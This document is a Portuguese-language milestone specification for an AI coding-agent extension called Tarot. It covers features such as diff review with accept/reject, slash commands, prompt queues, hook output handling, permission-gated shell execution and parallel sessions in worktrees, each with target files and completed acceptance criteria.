| **M6.10** | **Exportação Portável de Sessão `.zip`** | Kiro | P1 | `compactionService.ts` | ✅ Concluído |
| **M6.10b** | **Spec-to-Code Drift Check (`tarot.specs.checkDrift`)** | Kiro | P1 | `specService.ts` | ✅ Concluído |
| **M6.11** | **Autocomplete Inline de Arquivos & Símbolos (`@arquivo` / `#arquivo`) no Composer** | Kiro + Cursor | P0 | `M6.1b`, `panel.js`, `focusMode.js` | ✅ Concluído |
| **M6.12** | **Fila de Mensagens (*Prompt Queue*) enquanto o Agente Executa** | Kiro + Cursor | P0 | `agentPanelView.ts`, `panel.js` | ✅ Concluído |
| **M6.13** | **Guided Compaction (`/compact <diretriz>`)** | Kiro (Nov/2026) | P0 | `M6.2`, `compactionService.ts` | ✅ Concluído |
| **M6.14** | **Output Longo de Hooks Salvo em Arquivo (`> 3.000 chars`)** | Kiro (Nov/2026) | P0 | `hookEngine.ts` | ✅ Concluído |
| **M6.14b** | **Trigger `SubagentStop` em Agent Hooks** | Kiro (Nov/2026) | P0 | `hookEngine.ts`, `subagentManager.ts` | ✅ Concluído |
| **M6.15** | **Live Browser Preview (`localhost`) + Captura de Erros de Console no Chat** | Kiro `browser-harness` | P1 | `M6.4`, `devServerService.ts` | ✅ Concluído |
| **M6.16** | **Spec Task Waves (Execução por Ondas de Dependência)** | Kiro Specs | P1 | `specService.ts` | ✅ Concluído |
| **M6.16b** | **Evidence Summary Pré-PR Consolidado** | Frontier | P1 | `M6.10b`, `M6.16`, `specService.ts`, `gitReviewService.ts` | ✅ Concluído |
| **M6.17** | **Card Clicável de Comandos Pendentes no Chat (`▶ Run & Feed Output`)** | Cursor + Claude Code | P0 | `permissionsService.ts`, `agentPanelView.ts` | ✅ Concluído |
| **M6.18** | **Auto-Detecção de Diagnósticos Pós-Edição (`✦ Fix N errors` na Review Bar)** | Cursor + Windsurf | P0 | `M6.1`, `reviewSessionService.ts` | ✅ Concluído |
| **M6.19** | **Quick Fix Direto em Erros do Terminal (`registerTerminalQuickFixProvider`)** | Cursor + VS Code | P0 | `extension.ts`, `agentPanelView.ts` | ✅ Concluído |
| **M6.20** | **Compatibilidade Nativa com Regras Externas (`CLAUDE.md`, `.cursor/rules/*.mdc`, `.windsurfrules`)** | Cursor + Windsurf + Claude | P0 | `steeringService.ts` | ✅ Concluído |
| **M6.21** | **Execução Paralela Real em Background (Multi-Sessão Concorrente em Worktrees)** | Cursor + Zed | P1 | `agentPanelView.ts`, `worktreeManager.ts` | ✅ Concluído |
| **M6.22** | **Tab Autocomplete Inline (Ghost-Text FIM Opt-in via Ollama / Endpoint Local)** | Cursor + Zed | P1 | `extension.ts`, `tarotConfig.ts` | ✅ Concluído |
| **M6.23** | **Telemetria Local de Sessão (Tokens, Custo por Turno e Timeline de Ferramentas)** | Claude Code + Cursor | P1 | `sessionStore.ts`, `compactionService.ts`, `panel.js` | ✅ Concluído |
| **M6.24** | **Bugbot-Style PR Review Agent (Autofix via Background Agent)** | Cursor | P1 | `M6.1`, `gitReviewService.ts`, `M6.16b` | ✅ Concluído |
| **M6.25** | **Background Agents via Gatilho Externo (`@tarot` em GitHub/Slack/Linear)** | Cursor | P1 | `M6.21`, `permissionsService.ts` | ✅ Concluído |
| **M6.26** | **Automations por Evento de Git/PR (`on: push, pull_request`)** | Cursor | P1 | `M6.5`, `hookEngine.ts` | ✅ Concluído |
| **M6.27** | **MCP Marketplace Interno de Workspace/Time** | Cursor | P2 | `mcpConfigService.ts` | ✅ Concluído |
| **M6.28** | **Sign-In OAuth Diferido para MCP (Non-Blocking Auth)** | Kiro | P2 | `mcpConfigService.ts` | ✅ Concluído |
| **M6.29** | **Memória Persistente por Sub-Agente (Formato Steering)** | Kiro | P1 | `subagentManager.ts`, `steeringService.ts` | ✅ Concluído |
| **M6.30** | **Resumo Automático de Sessão sem Gatilho Manual** | Claude Code | P0 | `M6.13`, `compactionService.ts` | ✅ Concluído |
| **M6.31** | **Sincronização de Estado de Sessão entre Múltiplas Janelas** | Kiro | P2 | `sessionStore.ts`, `agentPanelView.ts` | ✅ Concluído |
| **M6.32** | **Output Styles — Personas de Resposta Reutilizáveis** | Claude Code | P1 | `steeringService.ts`, `M6.2` | ✅ Concluído |
| **M6.33** | **Safe Mode (Boot de Emergência sem AGENTS.md/Hooks/MCP/Skills)** | Claude Code | P1 | `extension.ts`, `permissionsService.ts` | ✅ Concluído |
| **M6.34** | **Modo Acessibilidade (Plain-Text / Screen Reader) no Painel Agêntico** | Claude Code | P2 | `agentPanelView.ts`, `panel.js` | ✅ Concluído |

---

## M6.1 — Cursor-Style Diff Review (`Accept / Reject` por Arquivo, Git e Non-Git)

### Objetivo
Entregar uma experiência de revisão de código estilo Cursor/Git nativa no VS Code após edições de qualquer agente BYOA (`claude`, `agy`, `codex`): abrir automaticamente o **Diff Editor (`Before ↔ Agent Edit`)** com botões de **`✓ Accept File`**, **`✕ Reject File`**, **`✓ Accept All`**, **`✕ Reject All`** e **`Next File`** no CodeLens, na barra de título do editor e na Status Bar — funcionando **tanto em repositórios Git quanto em pastas sem Git**.

### Arquivos-Alvo
- `[NEW]` `src/vs/workbench/contrib/tarotReview/browser/{tarotReview.contribution.ts,tarotReview.css}` & `[MODIFY]` `src/vs/workbench/workbench.common.main.ts` *(contrib Monaco isolado para ViewZone vermelha, ContentWidget de pills por hunk e OverlayWidget flutuante — impossível via Extension API; registrado em `PROJECT_CONTEXT.md` §5 e `MIGRATION_PLAN.md`)*
- `[NEW]` `extensions/tarot-core/src/review/{reviewSessionService.ts,reviewSessionModel.ts,diffHunkEngine.ts}`
- `[MODIFY]` `extensions/tarot-core/src/checkpoints/checkpointService.ts` & `src/git/gitReviewService.ts`
- `[MODIFY]` `extensions/tarot-core/src/views/{agentPanelView.ts,panelHtml.ts,panelProtocol.ts,panelStrings.ts}` & `media/webview/{panel.js,panel.css}`
- `[MODIFY]` `extensions/tarot-core/src/extension.ts`, `package.json` & `package.nls.json`
- `[NEW]` `extensions/tarot-core/src/test/{reviewSessionModel.test.ts,diffHunkEngine.test.ts}`

### Contratos & Especificação
1. **Snapshot pré-turno universal (Git e Non-Git)**:
   - Em `checkpointService.ts`, classifica corretamente arquivos Git rastreados modificados/deletados vs novos (`git status --porcelain -uall`) e, quando o workspace **não** tem `.git`, faz backup leve dos arquivos de texto existentes (≤ 512 KB) no checkpoint pré-turno para diffs `Before ↔ After` e `Reject` reversível.
2. **Inline Diff Review nativo no Editor Único (estilo Cursor)**:
   - `src/vs/workbench/contrib/tarotReview/` recebe o estado via comando interno `_tarot.inlineReview.setState` e renderiza diretamente no arquivo normal (sem split 2 colunas): linhas removidas em vermelho (`ViewZone`), linhas adicionadas em verde (`decoration`), pills flutuantes **`Accept`** / **`Reject`** por hunk (`ContentWidget`) e barra flutuante no rodapé central **`↑ 1 of N ↓ | File X/Y → | Reject File (Alt+N) | Accept File (Alt+Y)`** (`OverlayWidget`).
   - Apenas arquivos deletados usam fallback `vscode.diff` com `tarot-checkpoint-before:`.
3. **Controles na Review Bar do Chat & Sincronização**:
   - Review Bar expande automaticamente com **`✓ Accept All`**, **`✕ Reject All`**, estatísticas reais `+N -M` e botões **`✓`** / **`✕`** por arquivo, sincronizada com Editor Title, Status Bar, Focus Mode e `fileWriteGate`.

### Critérios de Aceite (DoD)
- [x] `TarotReviewSessionService` + `diffHunkEngine.ts` + contrib nativo `tarotReview` implementados com Accept/Reject por hunk e por arquivo, barra flutuante, Status Bar e atalhos `Alt+Y`/`Alt+N`.
- [x] `checkpointService.ts` classifica corretamente arquivos Git rastreados (`-uall`) e grava backups leves pré-turno em workspaces sem Git (≤ 512 KB).
- [x] `Reject Hunk` / `Reject File` restaura exatamente o bloco ou arquivo original; `Accept Hunk` / `Accept File` / `Accept All` limpa o overlay, decorações e estado pendente ao vivo.
- [x] Testes unitários passando (178/178) + `compile-extension:tarot-core` + `esbuild.mts` + `node build/next/index.ts transpile` + `pnpm run typecheck-client` com 0 erros + 0 ocorrências de `innerHTML`/`shell: true`.

> **Risco observado em concorrentes (Kiro):** relatos de usuários apontam o agente editando um snapshot interno em vez do arquivo real, gerando estado inconsistente entre o que é mostrado e o que está em disco. `Accept`/`Reject` em `M6.1` deve sempre operar sobre o arquivo real do workspace, nunca sobre uma cópia em memória desatualizada — já coberto pelo DoD acima, mantido como lembrete de regressão.

---

## M6.2 — Sistema Unificado de Slash Commands (`/comando`) no Chat e Focus Mode

### Objetivo
Unificar e expandir o sistema de `/comandos` estilo Kiro / Claude Code com autocomplete pesquisável, navegação por teclado (`↑`/`↓`/`Tab`/`Enter`) e suporte idêntico no **Painel Lateral** e no **Focus Mode**.

### Arquivos-Alvo
- `[NEW]` `extensions/tarot-core/src/commands/slashCommandRegistry.ts`
- `[MODIFY]` `extensions/tarot-core/src/views/agentPanelView.ts`
- `[MODIFY]` `extensions/tarot-core/src/views/focusModeView.ts`
- `[MODIFY]` `extensions/tarot-core/media/webview/panel.js` & `media/webview/focusMode.js`
- `[NEW]` `extensions/tarot-core/src/test/slashCommandRegistry.test.ts`

### Contratos & Especificação
- Comandos built-in agrupados por categoria:
  - **Workflow & Modes**: `/spec`, `/quick-spec`, `/bugfix`, `/plan`, `/vibe`, `/workflow`, `/focus`
  - **Code & Review**: `/review`, `/diff`, `/rewind`, `/undo`
  - **Session & Context**: `/compact`, `/recap`, `/context`, `/clear`, `/export`, `/help`
  - **Config & Tools**: `/model`, `/permissions`, `/hook`, `/schedule`, `/mcp`, `/steering`
  - **Dynamic Discovery**: `/<agent-profile>`, `/<skill-id>`, `/<steering-id>`

### Critérios de Aceite (DoD)
- [x] `slashCommandRegistry.ts` lista e filtra comandos estáticos + dinâmicos (agentes, skills, steering).
- [x] Menu `/` funciona por teclado e clique tanto no Painel Lateral quanto no Focus Mode.
- [x] `/diff`, `/permissions`, `/model`, `/recap`, `/compact`, `/hook`, `/schedule`, `/mcp`, `/help` executam ações reais.
- [x] Testes unitários para parsing, filtro fuzzy e despacho de comandos.

---

## M6.3 — Inline Quick Edit (`Ctrl+K`) + Quick Fix Agêntico (`Fix with Tarot`)

### Objetivo
Permitir editar código diretamente no editor via `Ctrl+K` com preview no Diff Review (`M6.1`) e corrigir diagnósticos (`Problems`) com 1 clique via lâmpada `Ctrl+.` (`✦ Fix with Tarot`).

### Arquivos-Alvo
- `[NEW]` `extensions/tarot-core/src/editors/inlineEditService.ts`
- `[NEW]` `extensions/tarot-core/src/editors/tarotCodeActionProvider.ts`
- `[MODIFY]` `extensions/tarot-core/src/extension.ts`, `package.json`, `package.nls.json`
- `[NEW]` `extensions/tarot-core/src/test/inlineEdit.test.ts`

### Critérios de Aceite (DoD)
- [x] `Ctrl+K` no editor coleta instrução + seleção/arquivo ativo, executa o agente BYOA e abre o diff no `M6.1` (`Accept / Reject`).
- [x] `CodeActionProvider` oferece `✦ Fix with Tarot` em erros/warnings e `✦ Explain / Refactor with Tarot` em seleções.
- [x] Respeita `vscode.workspace.isTrusted` e permissões configuradas.

---

## M6.4 — Colar & Arrastar Imagens no Chat e Focus Mode (`Ctrl+V` / Drag & Drop)

### Objetivo
Suportar colagem (`Ctrl+V`) e arraste (Drag & Drop) de screenshots/mockups (PNG, JPEG, WebP até 10 MB) no composer do Painel Lateral e do Focus Mode, salvando em `.tarot/attachments/` e anexando o caminho ao prompt BYOA.

### Arquivos-Alvo
- `[NEW]` `extensions/tarot-core/src/context/imageAttachmentService.ts`
- `[MODIFY]` `extensions/tarot-core/src/views/agentPanelView.ts`, `focusModeView.ts`
- `[MODIFY]` `extensions/tarot-core/media/webview/panel.js`, `focusMode.js`, `panel.css`, `focusMode.css`
- `[NEW]` `extensions/tarot-core/src/test/imageAttachmentService.test.ts`

### Critérios de Aceite (DoD)
- [x] Validação estrita de MIME (`image/png`, `image/jpeg`, `image/webp`, `image/gif`) com *magic bytes* e limite máximo de 10 MB; suporte complementar a PDFs e documentos binários (até 20 MB em `.tarot/attachments/`), pastas (Explorer e SO via `webkitGetAsEntry`), abas de editor (`codeeditors`) e `application/vnd.code.uri-list`.
- [x] Preview seguro em thumbnail (DOM puro, zero `innerHTML`) com botão remover, `Ctrl+V` com fallback `navigator.clipboard.read()` e Drag & Drop direto sem exigir `Shift` nas webviews do chat (`webviewElement.ts`).
- [x] Caminho absoluto da imagem/documento repassado aos adaptadores `claude`/`agy`/`codex`.

---

## M6.5 — Criação em Linguagem Natural de Agent Hooks & Schedules

### Objetivo
Adicionar fluxo *"Ask Tarot to create..."* nos editores visuais e na sidebar de Hooks e Schedules para gerar o JSON estruturado via agente BYOA, validar com `parseHookFile` / `isValidCronExpression` antes de gravar e abrir imediatamente no editor visual.

### Arquivos-Alvo
- `[NEW]` `extensions/tarot-core/src/commands/nlConfigGenerator.ts`
- `[MODIFY]` `extensions/tarot-core/src/views/visualConfigEditors.ts`, `extension.ts`, `package.json`
- `[NEW]` `extensions/tarot-core/src/test/nlConfigGenerator.test.ts`

### Critérios de Aceite (DoD)
- [x] Geração validada de Hooks (`.tarot/hooks/*.json`) e Schedules (`.tarot/schedules/*.json`) a partir de descrição em linguagem natural.
- [x] Rejeição segura de JSON inválido ou cron inválido antes de gravar em disco.

---

## M6.6 — Natural Language to Shell no Terminal com Gate de Permissões

### Objetivo
Comando `tarot.terminal.nlToShell` (`Ctrl+Shift+K` no terminal ou Command Palette) que traduz uma intenção em linguagem natural para comando shell seguro, valida via `permissionsService.evaluateShellCommand` e pede confirmação antes de enviar ao terminal ativo.

### Arquivos-Alvo
- `[NEW]` `extensions/tarot-core/src/commands/nlToShellCommand.ts`
- `[MODIFY]` `extensions/tarot-core/src/extension.ts`, `package.json`, `package.nls.json`
- `[NEW]` `extensions/tarot-core/src/test/nlToShell.test.ts`

### Critérios de Aceite (DoD)
- [x] Comandos `deny` na política de permissões são bloqueados antes de chegar ao terminal.
- [x] Preview do comando gerado + botão `Run in Terminal` / `Copy` / `Cancel`.

---

## M6.7 — Inline Code Diffs Coloridos (`+`/`-`) na Conversa + `Keep`/`Revert` por Arquivo

### Objetivo
Renderizar hunks coloridos (`+` verde / `-` vermelho) diretamente no card de arquivos alterados da conversa (Painel Lateral e Focus Mode), usando DOM puro (zero `innerHTML`) e conectados ao `TarotReviewSessionService` (`M6.1`).

### Arquivos-Alvo
- `[MODIFY]` `extensions/tarot-core/src/views/agentPanelView.ts`, `focusModeView.ts`
- `[MODIFY]` `extensions/tarot-core/media/webview/panel.js`, `panel.css`, `focusMode.js`, `focusMode.css`

### Critérios de Aceite (DoD)
- [x] Diff colapsável por arquivo dentro do chat com botões `Open Diff`, `✓` (Accept) e `✕` (Reject).
- [x] Zero `innerHTML`; 100% compatível com Dark e Light themes.

---

## M6.8 — Comando `/rewind` Interativo por Turno (*Fork* vs *Restore Checkpoint*)

### Objetivo
Permitir executar `/rewind` no chat para escolher qualquer turno anterior da sessão e decidir entre **Fork Conversation** (nova sessão a partir dali sem tocar arquivos) ou **Restore Checkpoint + Rewind** (restaurar código + conversa).

### Arquivos-Alvo
- `[NEW]` `extensions/tarot-core/src/views/rewindModel.ts`
- `[MODIFY]` `extensions/tarot-core/src/views/agentPanelView.ts`, `src/views/slashCommandDispatcher.ts`, `src/commands/slashCommandRegistry.ts`, `src/extension.ts`, `package.json`, `package.nls.json`
- `[NEW]` `extensions/tarot-core/src/test/rewindModel.test.ts`

### Critérios de Aceite (DoD)
- [x] QuickPick listando turnos com timestamp, resumo e indicador de checkpoint disponível.
- [x] Ambas as opções (`Fork` e `Restore Checkpoint`) testadas e funcionais.

---

## M6.9 — Painéis Redimensionáveis (Drag Handles) + Strip só de Ícones no Focus Mode

### Objetivo
Adicionar divisórias arrastáveis (drag handles) entre Sessions, Chat e Inspector no Focus Mode + modo colapsado (strip só de ícones) com persistência das larguras em `globalState`.

### Arquivos-Alvo
- `[NEW]` `extensions/tarot-core/src/views/focusModeLayout.ts`
- `[MODIFY]` `extensions/tarot-core/media/webview/focusMode.js`, `focusMode.css`
- `[MODIFY]` `extensions/tarot-core/src/views/focusModeView.ts`, `src/extension.ts`
- `[NEW]` `extensions/tarot-core/src/test/focusModeLayout.test.ts`

### Critérios de Aceite (DoD)
- [x] Drag handles suaves sem seleção de texto acidental; larguras persistidas entre sessões.
- [x] Toggle para colapsar sidebar esquerda em strip de ícones.
- [x] **Risco a evitar (queixa recorrente sobre a "Agents Window" do Cursor):** o Focus Mode redimensionável não pode perder diff view, navegação de arquivos ou funcionalidade de LSP presentes no editor clássico — validar lado a lado antes de concluir o marco.

---

## M6.10 — Exportação Portável de Sessão `.zip`

### Objetivo
Exportar uma sessão completa (transcrição Markdown, JSON da sessão, anexos e diffs) em um único arquivo `.zip` gerado em Node.js puro (sem binários externos).

### Arquivos-Alvo
- `[NEW]` `extensions/tarot-core/src/context/zipExporter.ts`
- `[MODIFY]` `extensions/tarot-core/src/views/agentPanelView.ts`, `src/commands/slashCommandRegistry.ts`, `src/extension.ts`, `package.json`, `package.nls.json`
- `[NEW]` `extensions/tarot-core/src/test/zipExporter.test.ts`

### Critérios de Aceite (DoD)
- [x] `.zip` válido gerado com `zlib.deflateRawSync` + cabeçalhos PKZIP padrão e testado por teste unitário.

---

## M6.10b — Spec-to-Code Drift Check (`tarot.specs.checkDrift`)

### Objetivo
Comando `tarot.specs.checkDrift` que compara o estado atual do código contra `.tarot/specs/<slug>/{requirements,design}.md` e gera relatório de aderência/drift.

### Arquivos-Alvo
- `[NEW]` `extensions/tarot-core/src/specs/specDriftCheck.ts`
- `[MODIFY]` `extensions/tarot-core/src/commands/specCommands.ts`, `package.json`, `package.nls.json`
- `[NEW]` `extensions/tarot-core/src/test/specDriftCheck.test.ts`

### Critérios de Aceite (DoD)
- [x] `tarot.specs.checkDrift` funcional para qualquer Spec do workspace, apontando requisitos/design sem cobertura correspondente no código atual.

---

## M6.11 — Autocomplete Inline de Arquivos & Símbolos (`@arquivo` / `#arquivo`) no Composer

### Objetivo
Permitir digitar `@` ou `#` seguido de qualquer parte do nome de arquivo, pasta, spec ou símbolo diretamente no composer do Painel Lateral e do Focus Mode, exibindo popup fuzzy navegável por teclado (`↑`/`↓`/`Tab`/`Enter`) sem abrir modais QuickPick.

### Arquivos-Alvo
- `[NEW]` `extensions/tarot-core/src/context/inlineMentionService.ts`
- `[MODIFY]` `extensions/tarot-core/src/views/{agentPanelView.ts,focusModeView.ts,panelProtocol.ts}`
- `[MODIFY]` `extensions/tarot-core/media/webview/{panel.js,panel.css,focusMode.js}`
- `[NEW]` `extensions/tarot-core/src/test/inlineMentionService.test.ts`

### Critérios de Aceite (DoD)
- [x] Digitar `@` ou `#` + texto no composer consulta arquivos/pastas/specs do workspace com ranking fuzzy e insere o chip diretamente ao confirmar.
- [x] Funciona por teclado e clique tanto no Painel Lateral quanto no Focus Mode, respeitando exclusões (`node_modules`, `.git`, `.tarot/sessions`, `.tarot/checkpoints`).

---

## M6.12 — Fila de Mensagens (*Prompt Queue*) enquanto o Agente Executa

### Objetivo
Permitir que o usuário continue digitando e enfileirando prompts de follow-up enquanto o agente executa o turno atual (em vez de bloquear com *"The agent is currently busy"*), exibindo a fila acima do composer com opções de editar, remover ou executar imediatamente ao fim do turno.

### Arquivos-Alvo
- `[MODIFY]` `extensions/tarot-core/src/views/{agentPanelView.ts,panelProtocol.ts,panelStrings.ts}`
- `[MODIFY]` `extensions/tarot-core/media/webview/{panel.js,panel.css}`
- `[NEW]` `extensions/tarot-core/src/test/promptQueue.test.ts`

### Critérios de Aceite (DoD)
- [x] Enviar mensagem durante `isRunning === true` adiciona à fila da sessão ativa (com snapshot dos anexos) e exibe pill/lista compacta acima do composer.
- [x] Ao concluir o turno sem cancelamento, o próximo item da fila é despachado automaticamente; cancelar o turno oferece limpar ou manter a fila.

---

## M6.13 — Guided Compaction (`/compact <diretriz>`)

### Objetivo
Estender `/compact` e `compactionService.ts` para aceitar instruções explícitas do usuário (ex.: `/compact Preserve as decisões de migração e os passos de validação`), garantindo que o resumo compactado destaque e preserve integralmente o foco solicitado.

### Arquivos-Alvo
- `[MODIFY]` `extensions/tarot-core/src/context/compactionService.ts`
- `[MODIFY]` `extensions/tarot-core/src/views/agentPanelView.ts`
- `[MODIFY]` `extensions/tarot-core/src/test/compactionService.test.ts`

### Critérios de Aceite (DoD)
- [x] `/compact <diretriz>` repassa a diretriz ao resumo estruturado e destaca uma seção `Guided Focus` preservada na compactação.
- [x] Testes unitários validam compactação guiada vs padrão.
- [x] **Risco a evitar (queixa recorrente em Cursor/Claude Code):** compactação nunca é silenciosa — todo resumo (manual ou automático, ver `M6.30`) exibe no chat o que foi preservado e o que foi condensado antes de seguir.

---

## M6.14 — Output Longo de Hooks Salvo em Arquivo (`> 3.000 chars`)

### Objetivo
Quando um Agent Hook produzir saída superior a 3.000 caracteres, salvar o log completo em `.tarot/hooks/output/<timestamp>-<hook>.log` e injetar no contexto apenas um resumo + caminho do arquivo, evitando estourar a janela de contexto.

### Arquivos-Alvo
- `[MODIFY]` `extensions/tarot-core/src/hooks/{hookTypes.ts,hookEngine.ts,hookRunner.ts}`
- `[MODIFY]` `extensions/tarot-core/src/test/hookEngine.test.ts`

### Critérios de Aceite (DoD)
- [x] Saídas de hook `> 3.000` chars gravam arquivo em `.tarot/hooks/output/` e retornam referência + tail truncado ao agente.

---

## M6.14b — Trigger `SubagentStop` em Agent Hooks

### Objetivo
Adicionar o gatilho `SubagentStop` ao `hookEngine.ts` e `subagentManager.ts`, disparado ao término de cada sub-agente para permitir validação ou uma instrução extra antes de retornar o resultado ao agente pai.

### Arquivos-Alvo
- `[MODIFY]` `extensions/tarot-core/src/hooks/{hookTypes.ts,hookEngine.ts}`
- `[MODIFY]` `extensions/tarot-core/src/agents/subagentManager.ts`
- `[MODIFY]` `extensions/tarot-core/src/test/hookEngine.test.ts`

### Critérios de Aceite (DoD)
- [x] Trigger `SubagentStop` suportado no schema `v1`, editor visual de hooks e execução de sub-agentes, respeitando `vscode.workspace.isTrusted`.

---

## M6.15 — Live Browser Preview (`localhost`) + Captura de Erros de Console no Chat

### Objetivo
Integrar o `devServerService.ts` com um painel Webview de Preview para apps locais (`http://127.0.0.1:*` / `http://localhost:*`), permitindo visualizar a aplicação rodando e enviar erros de console/runtime ou captura visual diretamente para o chat do agente em 1 clique.

### Arquivos-Alvo
- `[NEW]` `extensions/tarot-core/src/views/browserPreviewModel.ts`, `src/views/browserPreviewPanel.ts`
- `[MODIFY]` `extensions/tarot-core/src/crew/devServerService.ts`, `src/views/agentPanelView.ts`, `src/extension.ts`, `package.json`, `package.nls.json`
- `[NEW]` `extensions/tarot-core/src/test/browserPreviewModel.test.ts`

### Critérios de Aceite (DoD)
- [x] Restrito estritamente a origens locais (`localhost` / `127.0.0.1`), respeitando CSP segura e zero `innerHTML`.
- [x] Ação *"Send Console Error / Preview to Tarot"* anexa o diagnóstico diretamente ao composer ativo.

---

## M6.16 — Spec Task Waves (Execução por Ondas de Dependência)

### Objetivo
Evoluir o executor de ondas já existente (`src/specs/taskGraph.ts` + `src/specs/taskRunner.ts`, entregue no M3.6.7) para executar **em paralelo** as tarefas independentes dentro de uma mesma onda usando worktrees isolados (`worktreeManager.ts` / `M6.21`), com agregação de checkpoints e resultados por onda.

### Arquivos-Alvo
- `[MODIFY]` `extensions/tarot-core/src/specs/taskGraph.ts`, `src/specs/taskRunner.ts`
- `[MODIFY]` `extensions/tarot-core/src/commands/specCommands.ts`, `src/views/agentPanelView.ts`
- `[MODIFY]` `extensions/tarot-core/src/test/taskRunner.test.ts`

### Critérios de Aceite (DoD)
- [x] `Run All Tasks` oferece execução concorrente das tarefas independentes dentro da mesma onda em worktrees isolados (reaproveitando `computeTaskWaves` de `taskGraph.ts`).
- [x] Falha em uma tarefa de uma onda interrompe apenas as tarefas dependentes dela, preservando resultados e diffs das tarefas independentes concluídas. ✅ 2026-12-04 — `runTaskWaves` já pulava só os dependentes (`failedLabels`); faltava o teste que prova a preservação de resultados/checkpoints independentes (`taskRunner.test.ts`).

---

## M6.16b — Evidence Summary Pré-PR Consolidado

### Objetivo
Consolidar um **Evidence Summary** automático ao concluir `Run All Tasks` (ondas de `M6.16`) ou ao acionar **Pre-PR Review**, reunindo testes executados, status de lint/build, diff total e checagem de Spec Drift (`M6.10b`) em um cartão pronto para revisão humana ou descrição de PR.

### Arquivos-Alvo
- `[NEW]` `extensions/tarot-core/src/specs/evidenceSummary.ts`
- `[MODIFY]` `extensions/tarot-core/src/commands/specCommands.ts`, `src/git/gitReviewService.ts`
- `[NEW]` `extensions/tarot-core/src/test/evidenceSummary.test.ts`

### Critérios de Aceite (DoD)
- [x] Gera resumo Markdown estruturado (Spec, ondas/tarefas concluídas, testes/evidências, arquivos alterados e drift) copiável para PR ou exibido no chat.
- [x] `evidenceSummary.ts` (lógica pura, sem `vscode`): agrega `RunAllTasksSummary` (`M6.16`), execução gated de scripts `test`/`lint`/`build` detectados em `package.json` (via `executePendingShellCommand` + `permissionsService.evaluateShellCommand`), `ChangedFileInfo[]` (`gitReviewService`) e `SpecDriftReport` (`M6.10b`) em um veredito único `readyForPr`/`blockers`.
- [x] Comando `tarot.specs.evidenceSummary` (Command Palette + `editor/title` em `tasks.md`) exige `vscode.workspace.isTrusted`, pede confirmação antes de rodar cada comando detectado, abre o Markdown ao lado e copia para a área de transferência.
- [x] Testes unitários (`evidenceSummary.test.ts`): veredito pronto/bloqueado, truncamento de saída e detecção de scripts/gerenciador de pacotes por lockfile.

---

## M6.17 — Card Clicável de Comandos Pendentes no Chat (`▶ Run & Feed Output`)

### Objetivo
Quando um agente headless (`claude`/`agy`/`codex`) sugerir um comando shell bloqueado por permissão (ex.: `node --test`, `pnpm test`), renderizar um card clicável **`▶ Run & Send Output to Tarot`** diretamente na mensagem do chat, validando o comando via `permissionsService.evaluateShellCommand`, executando-o com `spawn(..., { shell: false })` ou terminal integrado e devolvendo o stdout/stderr ao agente em 1 clique.

### Arquivos-Alvo
- `[NEW]` `extensions/tarot-core/src/commands/pendingShellCard.ts`
- `[MODIFY]` `extensions/tarot-core/src/views/{agentPanelView.ts,panelProtocol.ts,panelStrings.ts}`
- `[MODIFY]` `extensions/tarot-core/media/webview/{panel.js,panel.css}`
- `[NEW]` `extensions/tarot-core/src/test/pendingShellCard.test.ts`

### Critérios de Aceite (DoD)
- [x] Comandos `deny` na política de permissões são bloqueados antes da execução; comandos aprovados rodam e anexam a saída ao próximo turno do agente.

---

## M6.18 — Auto-Detecção de Diagnósticos Pós-Edição (`✦ Fix N errors`)

### Objetivo
Escutar `vscode.languages.onDidChangeDiagnostics` nos arquivos tocados pela sessão de revisão (`M6.1`): se novos erros de compilação/lint surgirem após a edição do agente, exibir um pill **`✦ N error(s) — Fix with Tarot`** na Review Bar para corrigir em 1 clique.

### Arquivos-Alvo
- `[MODIFY]` `extensions/tarot-core/src/review/reviewSessionService.ts`
- `[MODIFY]` `extensions/tarot-core/src/views/agentPanelView.ts` & `media/webview/{panel.js,panel.css}`

### Critérios de Aceite (DoD)
- [x] Detecta diagnósticos `DiagnosticSeverity.Error` nos arquivos pendentes de revisão e dispara prompt focado com arquivo + mensagens exatas de erro ao clicar.

---

## M6.19 — Quick Fix Direto em Erros do Terminal (`registerTerminalQuickFixProvider`)

### Objetivo
Registrar `vscode.window.registerTerminalQuickFixProvider` para oferecer **`✦ Fix with Tarot`** diretamente na linha de erros do terminal integrado, enviando comando + saída de erro + arquivos do stack trace para o chat do agente.

### Arquivos-Alvo
- `[NEW]` `extensions/tarot-core/src/editors/terminalQuickFixProvider.ts`
- `[MODIFY]` `extensions/tarot-core/src/extension.ts`, `package.json`

### Critérios de Aceite (DoD)
- [x] Erros comuns de build/test/runtime no terminal oferecem ação rápida **`✦ Fix with Tarot`** que abre o chat com o diagnóstico anexado.

---

## M6.20 — Compatibilidade Nativa com Regras Externas (`CLAUDE.md`, `.cursor/rules/*.mdc`, `.windsurfrules`)

### Objetivo
Estender `steeringService.ts` para descobrir automaticamente arquivos de regras de outros ecossistemas (`CLAUDE.md`, `.cursorrules`, `.cursor/rules/*.mdc`, `.windsurfrules`, `.github/copilot-instructions.md`) respeitando `vscode.workspace.isTrusted`, além de oferecer comando 1-clique para importá-los em `.tarot/steering/`.

### Arquivos-Alvo
- `[MODIFY]` `extensions/tarot-core/src/steering/steeringService.ts`
- `[MODIFY]` `extensions/tarot-core/src/test/steeringService.test.ts`

### Critérios de Aceite (DoD)
- [x] Regras externas descobertas com precedência abaixo de `.tarot/steering/` e `AGENTS.md`, sem duplicação e com testes unitários cobrindo parsing de frontmatter `.mdc`.

---

## M6.21 — Execução Paralela Real em Background (Multi-Sessão Concorrente em Worktrees)

### Objetivo
Substituir o lock global único `runningSessionId` em `agentPanelView.ts` por `Map<sessionId, CancellationTokenSource>`, permitindo executar múltiplos agentes simultaneamente em sessões/Git Worktrees isolados com badge de progresso nas abas e notificação quando um agente em background concluir ou pedir aprovação.

### Arquivos-Alvo
- `[MODIFY]` `extensions/tarot-core/src/views/agentPanelView.ts`, `focusModeView.ts`
- `[MODIFY]` `extensions/tarot-core/src/agents/sessionConcurrency.ts` & `src/test/sessionConcurrency.test.ts`

### Critérios de Aceite (DoD)
- [x] Duas sessões em worktrees distintos rodam simultaneamente sem bloqueio mútuo; cada aba exibe seu próprio estado de execução e botão Stop independente.
  - `runningSessionId: string | undefined` + `activeCancellation: CancellationTokenSource | undefined` (lock global único) substituídos por `runningSessions: Map<sessionId, CancellationTokenSource>` em `agentPanelView.ts`. O único bloqueio restante é reentrância da **mesma** sessão; `checkSessionConcurrency` (`sessionConcurrency.ts`, já existente desde `M3.9c`) agora recebe a lista completa de sessões rodando (antes só via 1 slot) para decidir mutex de Spec / aviso de diretório compartilhado entre N sessões concorrentes.
